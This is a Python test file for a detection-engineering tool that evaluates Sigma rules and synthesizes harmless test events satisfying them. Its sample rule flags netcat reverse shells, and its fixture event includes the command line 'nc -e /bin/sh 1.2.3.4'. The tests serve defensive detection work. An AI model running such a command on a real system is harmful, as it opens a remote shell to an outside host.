import pytest

from sigmawitness import regexgen
from sigmawitness.matcher import rule_matches
from sigmawitness.witness import dnf, placeable, synthesize

from .conftest import rule_from_yaml

RULE = """
title: test rule
id: 11111111-1111-1111-1111-111111111111
logsource: {product: linux, category: process_creation}
detection:
    selection_img:
        Image|endswith: ['/nc', '/ncat']
    selection_cli:
        CommandLine|contains|all: [' -e ', '/bin/']
    filter_parent:
        ParentImage|startswith: '/usr/lib/'
    condition: all of selection_* and not filter_parent
"""


def ev(**kw):
    base = {"Image": "/usr/bin/nc", "CommandLine": "nc -e /bin/sh 1.2.3.4", "ParentImage": "/usr/bin/bash",
            "ParentCommandLine": "bash", "CurrentDirectory": "/", "User": "root", "LogonId": None}
    return base | kw


def test_matcher_semantics():
    r = rule_from_yaml(RULE)
    assert rule_matches(r, ev())
    assert rule_matches(r, ev(Image="/USR/BIN/NC"))                     # case-insensitive
    assert not rule_matches(r, ev(CommandLine="nc -e sh"))               # |all needs both
    assert not rule_matches(r, ev(ParentImage="/usr/lib/x/y"))           # filter
    assert not rule_matches(r, ev(Image=None))                           # absent field never matches
    assert rule_matches(r, ev(ParentImage=None))                         # ...so a negated one holds
    assert not rule_matches(r, None)


def test_regex_null_and_numbers():
    r = rule_from_yaml("""
title: t
logsource: {product: linux, category: process_creation}
detection:
    sel:
        CommandLine|re: '-W\\s?[0-9a-f]{2}'
        LogonId: 0
    empty:
        CurrentDirectory: null
    condition: sel and not empty
""")
    assert rule_matches(r, ev(CommandLine="x -W 0a", LogonId="0"))
    assert not rule_matches(r, ev(CommandLine="x -W 0a", LogonId="1000"))
    assert not rule_matches(r, ev(CommandLine="x -W 0a", LogonId="0", CurrentDirectory=None))


def test_dnf_shape():
    r = rule_from_yaml(RULE)
    conjs = dnf(r.conditions[0])
    assert len(conjs) == 2                                               # two images x one CLI conjunction
    assert all(any(neg for _f, _v, neg in c) for c in conjs)            # filter appears negated


def test_synthesis_satisfies_rule_and_is_inert_shaped():
    r = rule_from_yaml(RULE)
    w, why = synthesize(r)
    assert why == "ok"
    assert rule_matches(r, w.expected)
    assert placeable(w.image) and placeable(w.parent_image)
    assert "" not in w.argv and w.argv[0]
    assert " ".join(w.argv) == w.expected["CommandLine"]


def test_regex_sampler():
    for pat in [r"-(W|R)\s?(\s|\"|')([0-9a-fA-F]{2}\s?){2,20}(\s|\"|')", r"^/proc/\d+/mem$", r"(a|bc)+d{3}"]:
        s = regexgen.sample(pat)
        assert s is not None
        import re
        assert re.search(pat, s)


def test_corpus_witnesses(corpus):
    """Every rule of the pinned corpus gets a witness that its own rule accepts."""
    assert len(corpus) > 100
    for r in corpus:
        w, why = synthesize(r)
        assert w is not None, (r.title, why)
        assert rule_matches(r, w.expected), r.title
        assert "" not in w.argv, r.title
        assert placeable(w.image) and placeable(w.parent_image), r.title


def test_synthesis_is_deterministic(corpus):
    a = [synthesize(r)[0].to_dict() for r in corpus[:40]]
    b = [synthesize(r)[0].to_dict() for r in corpus[:40]]
    assert a == b


@pytest.mark.parametrize("path,ok", [("/usr/bin/x", True), ("/x", False), ("relative/x", False),
                                     ("/nonstandard/x", False), ("/tmp/", False)])
def test_placeable(path, ok):
    assert placeable(path) is ok
